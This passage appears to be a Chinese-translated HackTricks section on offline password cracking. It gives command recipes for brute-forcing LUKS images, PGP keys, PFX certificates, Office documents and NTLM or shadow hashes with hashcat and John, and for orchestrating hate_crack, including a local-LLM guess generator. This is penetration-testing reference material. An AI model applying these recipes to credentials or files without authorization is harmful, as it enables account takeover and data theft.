./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>LUKS 镜像

#### <span class="translation-source-anchor" id="method-1"></span>方法 1

安装：[https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>方法 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

另一个 LUKS 暴力破解教程：[http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>PGP/GPG 私钥

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### <span class="translation-source-anchor" id="cisco"></span>思科

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>DPAPI 主密钥

使用 [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py)，然后使用 john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>打开 Office 密码保护的列

如果你有一个 xlsx 文件，其中一列受密码保护，可以取消保护：

- **将其上传到 Google 云端硬盘**，密码会自动移除
- 要**手动** **移除**它：

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>PFX 证书

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>工具

**哈希示例：** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>哈希标识工具

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>密码字典

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - 密码**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**密码字典生成工具**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor)：高级键盘遍历生成器，可配置基础字符、键盘布局和路径。

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>John 变异

阅读 _**/etc/john/john.conf**_ 并进行配置

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Hashcat 攻击

- **字典攻击**（`-a 0`）并使用规则

**Hashcat** 自带一个**包含规则的文件夹**，但你也可以在[**这里找到其他有趣的规则**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules)。

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>解释并分析规则文件

Hashcat 规则按从左到右的顺序执行操作码。当操作作用于位置零时，很容易产生误解：`^e ^h ^t` 会先在开头添加 `e`，再添加 `h`，然后添加 `t`，因此会将 `password` 改为 `thepassword`。替换操作会按字节进行区分大小写的比较，因此像 `sa@` 这样的规则对大写字母 `A` 不起作用。在花费 GPU 时间之前，先用有代表性的小写、大写和大小写混合的基础词测试不熟悉的规则。<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) 可以显示每个中间候选项，也可以汇总完整规则文件中操作码的分布情况。操作码静态计数可以显示文件中的操作主要是追加、前置、替换还是截断字符。这些计数无法证明某条规则一定能破解密码，但有助于选择与目标群体已观察到的密码模式相匹配的规则集。<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>使用调试日志减少冗余规则

Hashcat 调试模式会将规则转换记录下来，并与常规状态和结果输出分开。模式 `4` 会写入 `baseword:rule:candidate`；模式 `5` 会附加源词表。务必显式设置 `--debug-file`。否则，Hashcat 会在其配置文件目录中打开 `hashcat.debugfile`，而重定向 stdout 捕获的是控制台流，而不是这些记录。调试文件以追加模式打开，因此进行新一轮测量前应删除或轮换旧文件；同时要妥善保护该文件，因为其中包含明文基础词和候选项。<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

使用 `frequency` 查找应用次数最多的规则，使用 `basewords` 衡量不同输入的覆盖情况，并使用 `candidates` 统计不同输出的数量。候选项排名通常是精简规则的最佳起点，因为即使某条规则应用频繁，也可能会让许多输入产生重复的候选项。将价值最高的规则复制到较小的文件中，用它对剩余哈希值重新运行，并比较各次运行的报告。模式 `5` 还可以显示每个源词表是否贡献了有用的基础词；如果数据中的冒号导致自动检测出现歧义，可使用 `--debug-mode 4` 或 `--debug-mode 5` 强制解析。<sup>[[6]](#references)[[9]](#references)</sup>

- **词表组合**攻击

使用 hashcat 可以**将两个词表合并为一个**。\
如果第一个列表包含单词 **“hello”**，第二个列表包含两行，分别是单词 **“world”** 和 **“earth”**。生成的单词将是 `helloworld` 和 `helloearth`。

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>语法驱动的组合攻击（加密 Office 文档示例）

密码即使很长并且包含多个字符类别，只要遵循已知语法，其**有效搜索空间**仍可能很小。对于在授权评估期间获取的加密 Office 文档，`office2john.py` 可提取密码验证记录；这样便能在本地进行猜测，而无需担心在线锁定、速率限制或 MFA。这并不会绕过文档加密。<sup>[[2]](#references)[[5]](#references)</sup>

去掉 John 添加在前面的文件名字段，让 Hashcat 只接收验证器：<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

应从提取出的前缀中选择 `-m`，而不是根据文件扩展名选择。Hashcat 将 `$office$*2007*`、`$office$*2010*` 和 `$office$*2013*` 映射到模式 `9400`、`9500` 和 `9600`；旧版 `$oldoffice$0/$1` 和 `$oldoffice$3/$4` 记录分别使用模式 `9700` 和 `9800`。<sup>[[3]](#references)</sup>

如果从密码复用、策略、提示或熟悉用户的人那里获得的信息揭示了某种模式（例如 `<word><number><optional !><word>`），则将可独立枚举的前缀作为左侧字典。此示例测试从 `0` 到 `99` 的数字；请根据评估中掌握的证据替换范围和变换规则。<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat 攻击模式 `1` 会将右侧字典的每一行追加到左侧字典的每一行，因此，在应用任何规则之前，分别包含 `L` 行和 `R` 行的文件会生成 `L × R` 个候选项。以下命令专用于旧版 `$oldoffice$3/$4` 记录；其他 Office 格式请更改模式。<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

这种预处理模式也适用于其他可离线验证的格式：针对某个组件，仅枚举可能的大小写、日期、分隔符、数字或标点，然后将其与剩余组件组合，而不是对名义上的完整长度进行暴力破解。<sup>[[4]](#references)[[5]](#references)</sup>

- **掩码攻击**（`-a 3`）

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>运行前验证 `.hcmask` 文件

格式错误的行可能混杂在有效掩码中而未被发现，因此应在启动攻击前验证整个文件及其估算的密钥空间。如果存在任何无效掩码，HashcatRosetta 会报告出错行并返回非零状态，因此适合在脚本或 CI 中进行检查。<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

不要使用通用 CSV 或文本解析器规范化掩码文件。Hashcat 支持从 `?1` 到 `?8` 的自定义字符集；仅当 `#` 是首字节时才将其视为注释，并且会在解释 `?` 标记前一次性移除反斜杠转义。因此，`#` 前的空白会被视为掩码数据，而转义可能改变某个序列是字面字符还是字符集标记。<sup>[[6]](#references)[[9]](#references)</sup>

- 字典 + 掩码（`-a 6`）/ 掩码 + 字典（`-a 7`）攻击

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>使用 hate_crack 执行针对目标训练的 Hashcat 轮次

在准备好哈希文件并确认其 Hashcat 模式后，[hate_crack](https://github.com/trustedsec/hate_crack) 会编排本地 Hashcat 轮次。Hashcat 本身必须另行安装。克隆时包含子模块，运行 `make`，然后启动交互会话；示例模式 `1000` 是 NTLM 模式，并非通用默认值。现有克隆副本在使用 PCFG 和 PRINCE-LING 选项前，需要运行 `git submodule update --init --recursive`。<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**从已恢复的明文中学习语法。** 先运行一轮初始字典/规则攻击，然后使用与目标相关的明文训练 `pcfg_cracker`。将 `pcfgRuleset` 中的 `config.json` 设置为已训练的规则集，然后选择 PCFG（菜单 `20`），将可能的结构流式传入 Hashcat；或者选择 PRINCE-LING（`21`），生成由语法引导的 PRINCE 基础列表。使用 `pcfgMaxCandidates` 和 `pcfgPrinceLingMaxCandidates` 限制这两个生成器；hate_crack 不会替你训练语法。PCFG 会学习诸如“基础词加数字和符号”这类结构的概率，不同于[组合攻击示例](#grammar-driven-combinator-attacks-encrypted-office-example)中的固定语法。<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**根据已知密码反向推导规则。** Spoonman（菜单 `22`）读取明文语料（包括当前会话中非空的 `.out` 文件），并推导出小写字母基词和 Hashcat 规则，以重现观测到的密码。它根据每条规则能够重现的语料库密码数量为规则排名。从覆盖率最高的 50% 规则档开始；只有新增密钥空间确有必要时才继续扩展。如果覆盖率受限的原因是缺少词干而非变形方式，则将推导出的基词与其他相关词表结合使用。Hashcat 每条规则最多接受 31 个函数，其位置字符集只能表示索引 `0`–`35`；如果密码无法编码，Spoonman 就会使用字面基词和空操作规则。超大型语料库可能触及其有界内存计数器的上限，因此应查看报告的覆盖率，而不要假定能够完整重现。独立复用输出前，请参阅 [Hashcat 规则行为](#explain-and-profile-rule-files)。<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**根据现有证据选择生成器。** OMEN（`13`）根据密码列表训练字符转移模型，并按概率顺序枚举候选项，数量上限由 `omenMaxCandidates` 设定。Markov 暴力破解（`15`）则可根据当前的 `.out` 破解结果或所选列表构建 `.hcstat2` 表，并测试一段递增长度范围。当目标情报是文字内容而非密码时，N-gram（`16`）会将语料（包括 gzip 输入）传给 `ngramX.bin`；其默认分组大小为三。这些是彼此不同的方案，并非同一份候选列表的三个副本。<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**只扩展规模小且合理的候选池。** Permutation（`17`）会重新排列输入词中的所有字符，因此仅一个八字符单词就会产生 `8!` 种排列。Combipow（`19`）会从简短的口令词池中生成非空子集组合；`-s` 会插入空格，而该工具拒绝超过 63 行的输入。Combinator（`6`）可通过 `--sepFill` 使用分隔符拼接多个词表；普通的双词表拼接已由上文介绍的 [Hashcat 原生组合器](#hashcat-attacks)实现。<sup>[[13]](#references)[[14]](#references)</sup>

**为反馈式攻击设定预算。** Fingerprint（`5`）会逐轮以不断增加的片段长度扩展新破解出的密码，而不是每轮重新扩展整个语料库；当组合密钥空间超过阈值时，它会跳过规模过大的 `-a 1` 遍历。Hybrid（`7`）会先尝试成本较低的 `?s?d` 修饰，再尝试范围更广的 `?a` 前置／后置掩码，并由 `hcatHybridMaxRuntime` 限制运行时长。这一点很重要，因为混合遍历的成本等于词表大小乘以掩码空间，因此对大型列表使用宽泛掩码，成本可能远超初始遍历。<sup>[[13]](#references)[[14]](#references)</sup>

**使用本地 LLM 根据已恢复的密码生成候选项。** 初始遍历产生非空 `<hashfile>.out` 后，hate_crack 的 LLM 攻击（主菜单 `12`，**已破解密码**子菜单 `3`）可以推断目标专属的基词、年份、后缀和大小写习惯， 然后向 Hashcat 提交新的候选项。对于较小的语料库，可将恢复出的明文纳入模型提示；较大的语料库则会被汇总为统计数据。这种方法能够泛化已观察到的惯例，而不只是重放上文固定的[规则](#explain-and-profile-rule-files)或[掩码](#hashcat-attacks)。<sup>[[13]](#references)[[14]](#references)</sup>

在 hate_crack 的 `.env` 中配置已启动服务的本地 Ollama 模型；它不会自动拉取模型。`OLLAMA_NO_CLOUD=true` 会拒绝带有云端标签的模型和异地端点地址。仅使用 localhost 端点并不足够：Ollama 可能会将 `-cloud` 模型代理到远程，而提示中可能包含恢复出的明文或语料统计数据。此设置仍允许连接私有网络端点，也无法排除传输代理，因此在发送客户数据前，请先确认推理路径。<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

在投入更多预算前，应将候选项产出与成本更低的规则、掩码和针对目标训练的遍历进行比较。模型负责生成猜测；Hashcat 仍负责用这些猜测测试哈希。<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Hashcat 模式

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

破解 Linux 哈希——/etc/shadow 文件

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

破解 Windows 哈希

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

破解常见应用程序哈希

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [GoBruteforcer 内幕：AI 生成的服务器默认配置、弱密码与以加密货币为重点的活动](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper `office2john.py` 转换器的源代码](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcat 示例哈希与 Microsoft Office 模式](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat 组合攻击](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [凭据规划](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta 仓库](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat 调试文件实现](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat 命令行帮助](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta：解读密码破解的罗塞塔石碑](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Cracker 仓库与用法](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN 仓库与用户指南](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonman 原始问题与规则推导设计](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack 仓库与攻击文档](https://github.com/trustedsec/hate_crack)
- [14] [hate_crack 2.0 之后的新变化](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crack 的 LLM 目标策略](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [bkcrack 用法](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack 已知明文教程](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [BruteSpray 仓库和使用方法](https://github.com/x90skysn3k/brutespray)
- [19] [bruter 仓库和使用方法](https://github.com/vflame6/bruter)
- [20] [Cobalt Strike 用户指南：启动 Team Server](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Neo4j 配置设置：`dbms.security.auth_max_failed_attempts` 和 `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Vault 用户锁定](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
